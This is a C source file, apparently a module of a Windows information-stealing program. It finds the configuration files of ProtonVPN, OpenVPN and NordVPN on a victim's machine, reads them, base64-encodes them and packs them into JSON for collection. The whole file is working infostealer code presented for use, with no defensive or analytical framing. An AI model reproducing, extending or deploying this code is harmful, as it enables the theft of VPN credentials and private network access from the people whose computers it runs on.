#include "zerin.h"
#include "commands/creds_json.h"
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

/* ── VPN config extraction ────────────────────────────────────────────
   Grabs config files from ProtonVPN, OpenVPN, NordVPN.
   Files are base64-encoded into JSON.                                  */

#define VPN_FILE_MAX  (512 * 1024)  /* 512 KB per file */

/* Helper: build path from env var + suffix */
static int build_path(char *out, size_t cap, const char *env, const char *suffix) {
    const char *base = getenv(env);
    if (!base) return -1;
    snprintf(out, cap, "%s\\%s", base, suffix);
    return 0;
}

/* Helper: check if file/dir exists */
static int path_exists(const char *path) {
    DWORD attrs = GetFileAttributesA(path);
    return (attrs != INVALID_FILE_ATTRIBUTES);
}

/* Read file up to max_bytes, return base64-encoded malloc'd string. NULL on failure. */
static char *read_file_b64(const char *path, size_t max_bytes) {
    HANDLE hFile = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return NULL;

    DWORD fsize = GetFileSize(hFile, NULL);
    if (fsize == 0 || fsize > (DWORD)max_bytes) {
        CloseHandle(hFile);
        return NULL;
    }

    uint8_t *data = (uint8_t *)malloc(fsize);
    if (!data) { CloseHandle(hFile); return NULL; }

    DWORD bytesRead;
    if (!ReadFile(hFile, data, fsize, &bytesRead, NULL) || bytesRead == 0) {
        free(data);
        CloseHandle(hFile);
        return NULL;
    }
    CloseHandle(hFile);

    size_t b64_len = 0;
    char *b64 = base64_encode(data, bytesRead, &b64_len);
    free(data);
    return b64;
}

/* Grab all files matching a wildcard pattern, emit as JSON array entries */
static void grab_vpn_wildcard(json_buf_t *files_arr, const char *dir, const char *pattern) {
    char search[MAX_PATH];
    snprintf(search, sizeof(search), "%s\\%s", dir, pattern);

    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA(search, &fd);
    if (hFind == INVALID_HANDLE_VALUE) return;

    do {
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
        if (fd.nFileSizeLow > VPN_FILE_MAX) continue;

        char filepath[MAX_PATH];
        snprintf(filepath, sizeof(filepath), "%s\\%s", dir, fd.cFileName);

        char *b64 = read_file_b64(filepath, VPN_FILE_MAX);
        if (!b64) continue;

        jb_begin_obj(files_arr);
        jb_kv(files_arr, "name", fd.cFileName);
        jb_kv(files_arr, "data", b64);
        jb_end_obj(files_arr);

        free(b64);
    } while (FindNextFileA(hFind, &fd));

    FindClose(hFind);
}

/* Grab a single named file, emit as JSON array entry */
static void grab_vpn_file(json_buf_t *files_arr, const char *dir, const char *filename) {
    char path[MAX_PATH];
    snprintf(path, sizeof(path), "%s\\%s", dir, filename);

    char *b64 = read_file_b64(path, VPN_FILE_MAX);
    if (!b64) return;

    jb_begin_obj(files_arr);
    jb_kv(files_arr, "name", filename);
    jb_kv(files_arr, "data", b64);
    jb_end_obj(files_arr);

    free(b64);
}

/* ── Main VPN grabber ─────────────────────────────────────────────── */

void creds_grab_vpn(json_buf_t *j, json_buf_t *errors) {
    (void)errors;
    jb_begin_arr(j, "vpn");

    char dir[MAX_PATH];

    /* 1. ProtonVPN — user.config */
    if (build_path(dir, sizeof(dir), "LOCALAPPDATA", "ProtonVPN") == 0 && path_exists(dir)) {
        jb_begin_obj(j);
        jb_kv(j, "name", "ProtonVPN");
        jb_begin_arr(j, "files");
        grab_vpn_file(j, dir, "user.config");
        jb_end_arr(j);
        jb_end_obj(j);
    }

    /* 2. OpenVPN — *.ovpn configs */
    {
        char ovpn_dir[MAX_PATH];
        const char *userprofile = getenv("USERPROFILE");
        if (userprofile) {
            snprintf(ovpn_dir, sizeof(ovpn_dir), "%s\\OpenVPN\\config", userprofile);
            if (path_exists(ovpn_dir)) {
                jb_begin_obj(j);
                jb_kv(j, "name", "OpenVPN");
                jb_begin_arr(j, "files");
                grab_vpn_wildcard(j, ovpn_dir, "*.ovpn");
                jb_end_arr(j);
                jb_end_obj(j);
            }
        }
    }

    /* 3. NordVPN — user.config + NordVPN.exe.config */
    if (build_path(dir, sizeof(dir), "LOCALAPPDATA", "NordVPN") == 0 && path_exists(dir)) {
        jb_begin_obj(j);
        jb_kv(j, "name", "NordVPN");
        jb_begin_arr(j, "files");
        grab_vpn_file(j, dir, "user.config");
        grab_vpn_file(j, dir, "NordVPN.exe.config");
        jb_end_arr(j);
        jb_end_obj(j);
    }

    jb_end_arr(j);
}
